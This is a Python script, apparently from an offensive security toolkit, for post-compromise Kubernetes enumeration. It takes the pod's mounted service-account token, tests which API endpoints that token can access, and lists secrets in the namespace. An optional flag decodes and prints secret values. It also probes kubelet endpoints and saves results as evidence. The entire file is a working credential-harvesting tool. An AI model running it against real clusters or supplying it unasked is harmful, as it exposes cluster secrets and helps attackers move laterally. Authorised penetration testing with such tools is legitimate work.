#!/usr/bin/env python3
"""kubernetes-security - post-compromise cluster enumeration.

Uses the mounted service-account token: token review against the API server,
secret dump across reachable namespaces, RBAC self-check, and kubelet probing.
Read-only GETs; nothing is created or deleted.
"""
import argparse
import json
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

SA = "/var/run/secrets/kubernetes.io/serviceaccount/token"
NS = "/var/run/secrets/kubernetes.io/serviceaccount/namespace"
CA = "/var/run/secrets/kubernetes.io/serviceaccount/ca.crt"


def token(path):
    try:
        return open(path).read().strip()
    except Exception:
        return ""


def api(server, tok, path, timeout=10):
    return net.get(server.rstrip("/") + path, timeout=timeout,
                   headers={"Authorization": f"Bearer {tok}",
                            "Accept": "application/json"})


def run(a):
    log.banner("kubernetes")
    tok = a.token or token(SA)
    if not tok:
        log.err("nol token; mount SA atau --token")
        return 1
    server = a.server or "https://kubernetes.default.svc"
    ns = open(NS).read().strip() if os.path.isfile(NS) else "default"
    log.info(f"server {server} namespace {ns}")

    checks = [
        ("self", "/apis/authentication.k8s.io/v1/selfsubjectreviews"),
        ("namespaces", "/api/v1/namespaces"),
        ("pods", f"/api/v1/namespaces/{ns}/pods"),
        ("secrets", f"/api/v1/namespaces/{ns}/secrets"),
        ("sa", f"/api/v1/namespaces/{ns}/serviceaccounts"),
        ("clusterroles", "/apis/rbac.authorization.k8s.io/v1/clusterroles"),
        ("nodes", "/api/v1/nodes"),
    ]
    access = {}
    for name, path in checks:
        r = api(server, tok, path, a.timeout)
        access[name] = r.status
        if r.status == 200:
            log.ok(f"{name:<14} 200  {r.length}b")
            if name in ("secrets", "pods", "nodes"):
                try:
                    data = r.json()
                    items = data.get("items", [])
                    log.raw(f"    {len(items)} objek: " +
                            ", ".join(i.get("metadata", {}).get("name", "?")
                                      for i in items[:8]))
                except Exception:
                    pass
        else:
            log.info(f"{name:<14} {r.status}")

    # secret values
    r = api(server, tok, f"/api/v1/namespaces/{ns}/secrets", a.timeout)
    dumped = []
    if r.status == 200:
        try:
            for item in r.json().get("items", [])[: a.max_secrets]:
                name = item["metadata"]["name"]
                data = item.get("data") or {}
                keys = list(data)
                log.ok(f"secret {name}: {len(keys)} key ({', '.join(keys[:5])})")
                dumped.append({"name": name, "keys": keys})
                if a.show and keys:
                    import base64
                    for k in keys[:3]:
                        try:
                            val = base64.b64decode(data[k]).decode("utf-8", "ignore")[:80]
                            log.raw(f"    {k} = {val}")
                        except Exception:
                            pass
        except Exception as e:
            log.warn(f"parse secrets: {e}")

    if a.kubelet:
        port = a.kubelet_port
        for path in ("/pods", "/healthz", "/metrics"):
            r = net.get(f"https://{a.node or '127.0.0.1'}:{port}{path}", timeout=a.timeout)
            log.ok(f"kubelet {path} -> {r.status} {r.length}b") if r.status else \
                log.info(f"kubelet {path} -> {r.status or r.error}")

    if a.evidence:
        log.save(a.evidence, "k8s.json", json.dumps({"access": access, "secrets": dumped},
                                                    indent=2))
    return 0


def add_args(p):
    p.add_argument("--server", default="")
    p.add_argument("--token", default="")
    p.add_argument("--node", default="")
    p.add_argument("--kubelet", action="store_true")
    p.add_argument("--kubelet-port", type=int, default=10250)
    p.add_argument("--show", action="store_true", help="decode nilai secret")
    p.add_argument("--max-secrets", type=int, default=20)
    p.add_argument("--timeout", type=float, default=10)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="kubernetes_security", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
